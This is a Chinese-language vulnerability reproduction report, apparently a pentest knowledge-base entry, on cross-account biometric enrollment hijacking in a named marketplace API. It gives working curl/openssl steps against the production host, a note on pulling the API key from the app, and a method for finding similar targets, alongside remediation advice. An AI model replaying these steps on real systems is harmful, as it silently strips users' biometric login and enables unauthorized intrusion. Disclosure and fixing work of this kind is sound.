# OnePlace marketplace-api：生物识别 deviceId 是跨账号全局主键 → 任意账号可静默替换他人生物识别绑定

## 一句话
`POST /app/api/v1/auth/biometric/enroll` 把 `deviceId` 当成**全局唯一主键**而不是 `(账号, deviceId)` 复合键：另一个已认证账号用同一个 `deviceId` 提交自己的公钥时，服务端不返回 409/400，而是返回 `200 BIOMETRIC_ENROLLMENT_REPLACED`（`replacedPreviousEnrolment=true`），原账号的生物识别绑定被静默抹除（`enrolled=false`、`devices=[]`）—— 即**跨账号设备占用 + 生物凭据劫持**。

**边界（不夸大）**：归属随最后一次 enroll 的 JWT `sub`。劫持者用自己私钥只能签出**自己**账号的 accessToken，签不出受害者身份；被替换的受害者私钥立即失效。因此定级 **medium**，不是跨账号 token 签发。

## 前置条件
1. `X-API-Key`：移动端 App 内置常量（可从客户端内存/流量取，见知识库 `flutter-dart-heap-plaintext-apikey-harvest-gate-oracle`）。
2. **两个自有可登录账号**：A（扮演受害者，先绑定）+ B（验证者，抢占）。各持自己的 `Authorization: Bearer <AT>`。注册免费、无需真实设备。
3. 目标 `deviceId`：≥10 字符的 **OS 稳定设备标识**（OpenAPI 描述为 "Stable device identifier from the OS"）。**它不是自增/可枚举 id**，必须先以某种方式获知——这是本漏洞只能定 medium 的唯一原因。
4. 验证者自生成 RSA2048 密钥对；签名算法 `SHA256withRSA`（enroll 响应 `algorithm=RSA/keySize=2048` 与 challenge 响应 `signatureAlgorithm=SHA256withRSA` 均明示）。
5. `curl --noproxy '*'` 直连（走本机代理会被改写成 403/代理页，本目标最常见假阴性）；单发间隔 0.6~1s。

```
BASE=https://marketplace-api.oneplace-platform.com/app/api/v1
KEY='<X-API-Key>'        # 脱敏占位，勿把真值写进任何文档
AT_A='<受害者账号 access token>'   # 仅用于模拟受害者绑定
AT_B='<验证者账号 access token>'
DID='<目标 deviceId>'
```

## 复现步骤

### 0) 生成两套密钥
```bash
openssl genrsa -out kA.pem 2048 && openssl rsa -in kA.pem -pubout -out kA.pub
openssl genrsa -out kB.pem 2048 && openssl rsa -in kB.pem -pubout -out kB.pub
# enroll 的 publicKey 字段要整段 SPKI PEM（含 BEGIN/END 行，JSON 里用 \n 转义）
```

### 1) 受害者账号 A 正常把 DID 绑定成自己的生物凭据（基线）
```bash
curl -s --noproxy '*' -i -X POST "$BASE/auth/biometric/enroll" \
  -H "X-API-Key: $KEY" -H "Authorization: Bearer $AT_A" \
  -H 'Content-Type: application/json' \
  -d "{\"deviceId\":\"$DID\",\"publicKey\":\"-----BEGIN PUBLIC KEY-----\n$(sed '1d;$d' kA.pub | tr -d '\n')\n-----END PUBLIC KEY-----\",\"deviceInfo\":\"artex-A\",\"deviceName\":\"A-device\"}"
```
→ **HTTP 201**
```json
{"reason":"BIOMETRIC_ENROLLMENT_SUCCESS","data":{"enrolled":true,"deviceId":"<DID>","algorithm":"RSA","keySize":2048,"replacedPreviousEnrolment":false}}
```

回读确认归属：
```bash
curl -s --noproxy '*' "$BASE/auth/biometric/status" -H "X-API-Key: $KEY" -H "Authorization: Bearer $AT_A"
```
→ `HTTP 200 {"data":{"enrolled":true,"biometricEnabled":true,"enrolledDevicesCount":1,"devices":[{"deviceId":"<DID>","deviceName":"A-device"}]}}`

### 2) 另一账号 B 用**同一个 deviceId** enroll（核心判据）
```bash
curl -s --noproxy '*' -i -X POST "$BASE/auth/biometric/enroll" \
  -H "X-API-Key: $KEY" -H "Authorization: Bearer $AT_B" \
  -H 'Content-Type: application/json' \
  -d "{\"deviceId\":\"$DID\",\"publicKey\":\"-----BEGIN PUBLIC KEY-----\n$(sed '1d;$d' kB.pub | tr -d '\n')\n-----END PUBLIC KEY-----\",\"deviceInfo\":\"artex-B\",\"deviceName\":\"B-device\"}"
```
→ **HTTP 200（不是 409/400）**
```json
{"reason":"BIOMETRIC_ENROLLMENT_REPLACED","status":"Biometric Enrolment Replaced",
 "message":"Biometric authentication is now set up on this device. Any device previously set up for this account can no longer be used.",
 "data":{"enrolled":true,"deviceId":"<DID>","algorithm":"RSA","keySize":2048,"replacedPreviousEnrolment":true,"enrolledAt":"..."}}
```

### 3) 回读受害者 A —— 绑定被静默抹除
```bash
curl -s --noproxy '*' "$BASE/auth/biometric/status" -H "X-API-Key: $KEY" -H "Authorization: Bearer $AT_A"
curl -s --noproxy '*' "$BASE/auth/biometric/status" -H "X-API-Key: $KEY" -H "Authorization: Bearer $AT_B"
```
→ A：`{"enrolled":false,"biometricEnabled":false,"enrolledDevicesCount":0,"devices":[]}`
→ B：`{"enrolled":true,"deviceId":"<DID>","deviceName":"B-device","biometricEnabled":true,"enrolledDevicesCount":1}`

### 4) 边界界定（决定危害上限，必做）
challenge 端点是公开的（**只带 X-API-Key，不需要 JWT**）：
```bash
curl -s --noproxy '*' -X POST "$BASE/auth/biometric/request-challenge" \
  -H "X-API-Key: $KEY" -H 'Content-Type: application/json' -d "{\"deviceId\":\"$DID\"}"
# → 200 {"reason":"BIOMETRIC_CHALLENGE_ISSUED","data":{"challengeToken":"...","nonce":"...","signatureAlgorithm":"SHA256withRSA","expiresIn":180}}
```
- 用 **B（现 owner）私钥**对 nonce 做 SHA256withRSA → `POST /auth/biometric/authenticate` → `200 BIOMETRIC_AUTH_SUCCESS`，但 JWT payload 的 `sub` 是 **B 自己** ⇒ 不是跨账号 token 签发。
- 用 **A（被替换的原私钥）**签名 → `401 {"reason":"BIOMETRIC_INVALID_SIGNATURE","message":"Invalid biometric signature. Authentication failed."}` ⇒ 受害者原凭据彻底失效。
- 劫持**之前**签发的 challengeToken 在替换后作废 → `400 {"reason":"BIOMETRIC_INVALID_CHALLENGE"}`。

### 5) 前置门槛
不带 Authorization 直接 enroll：
```bash
curl -s --noproxy '*' -i -X POST "$BASE/auth/biometric/enroll" -H "X-API-Key: $KEY" \
  -H 'Content-Type: application/json' -d "{\"deviceId\":\"$DID\",\"publicKey\":\"...\"}"
# → 401 / 174B {"error":"Unauthorized","message":"Access token is required. Please include 'Authorization: Bearer <token>' header"}
```
⇒ 需任一有效账号（注册免费即可），**不需要受害者任何凭据**；但需要知道受害者 deviceId。

### 6) 收尾清理（必做）
```bash
curl -s --noproxy '*' -i -X DELETE "$BASE/auth/biometric/revoke?deviceId=$DID" \
  -H "X-API-Key: $KEY" -H "Authorization: Bearer $AT_B"
# → 200 {"reason":"BIOMETRIC_REVOKED"}；两个账号 status 均回到 enrolled:false, devices:[]
```

## 判据速查（缺一不可）
| # | 判据 |
|---|---|
| ① | 受害者 A 首次 enroll → **201** `BIOMETRIC_ENROLLMENT_SUCCESS`，status `enrolled=true` |
| ② | **另一个账号** B 用同一 deviceId enroll → **200** `BIOMETRIC_ENROLLMENT_REPLACED`、`replacedPreviousEnrolment=true`（**不是 409/400**，即服务端没有 (account, deviceId) 唯一约束、也没有归属校验） |
| ③ | 回读 A 的 status → `enrolled=false` / `devices:[]`（跨账号破坏的直接证据） |
| ④ | 回读 B 的 status → `enrolled=true` 且持有该 deviceId（占用成立） |
| ⑤ | 用 A 的旧私钥签名 → 401 `BIOMETRIC_INVALID_SIGNATURE`（受害者凭据真失效） |
| ⑥ | 用 B 私钥签名 → 200 且 JWT `sub` 是 B（**不是** A）⇒ 不是跨账号 token，别上调定级 |

## 失败 / 误判常见原因
- **只做单账号重复 enroll 就下结论**：同账号二次 enroll 也会返回 REPLACED，那只是本账号正常更新，不是跨账号。**必须双账号 + 回读受害者状态**。
- **只看第 ② 步的 HTTP 200**：`BIOMETRIC_ENROLLMENT_REPLACED` 是必要证据之一，但没有第 ③ 步受害者 status 归零就不能叫跨账号破坏。
- 忘了 `--noproxy '*'`：代理返回 403/代理页，被误判成接口不通（本目标最常见假阴性）。
- 缺 `Authorization`：401 `Access token is required...`，这不是漏洞失败，是门槛界定依据。
- `publicKey` 不是合法 SPKI PEM（换行没转义 / 只贴了 base64 体）：400/422。
- 公私钥不成对：`BIOMETRIC_INVALID_SIGNATURE`（401），别当成"劫持失败"。
- challenge 有时效（`expiresIn=180`）且一次有效：超时或复用旧 token → `BIOMETRIC_INVALID_CHALLENGE`（400）。
- 打错前缀：业务前缀是 `/app/api/v1`，不是 `/v1`；缺 `X-API-Key` 会先被网关挡掉。

## 影响
- 攻击者仅需**任意一个免费注册账号** + 已知受害者 deviceId，即可静默抹除受害者的生物识别绑定（受害者侧表现为"生物识别突然失效"，无任何通知），并把该设备占为自己的生物识别凭据。
- 属持久性状态破坏（跨会话，非一次性）：可反复抢占；受害者重新 enroll 后攻击者又能再替换一次（互踢）。
- 是账号安全面的降级/拒绝服务，但不直接产生资金动作、不签发跨账号会话。

## 修复建议
1. `(accountId, deviceId)` 建复合唯一索引，跨账号命中时返回 **409 DEVICE_ALREADY_ENROLLED** 而不是替换。
2. 替换语义**只能作用于本账号**：替换前必须校验 `原有绑定的 accountId == 当前 JWT sub`。
3. deviceId 由服务端下发（enrollment 前先签发一次性 device token），不接受客户端自证。
4. enroll / replace / revoke 全部记审计日志（sub、deviceId、IP、UA）并推送安全通知。

## 通用找法（同类目标）
OpenAPI / 前端产物 `grep -E 'biometric|webauthn|passkey|deviceId|device_id'`，挑「enroll/register 请求体自带 deviceId、路径不带 user 维度、无 Idempotency 校验」的端点，按 **受害者绑定 → 他账号同 deviceId 抢占 → 回读受害者状态 → 用旧私钥验签 → 用新私钥解 JWT 看 sub** 五步验证。同类缺陷常见于：把设备指纹当全局主键的自研生物识别模块、把 `pushToken`/`fingerprint` 当唯一键的消息推送绑定、以及把 `deviceId` 直接当 owner 的"免密登录设备列表"。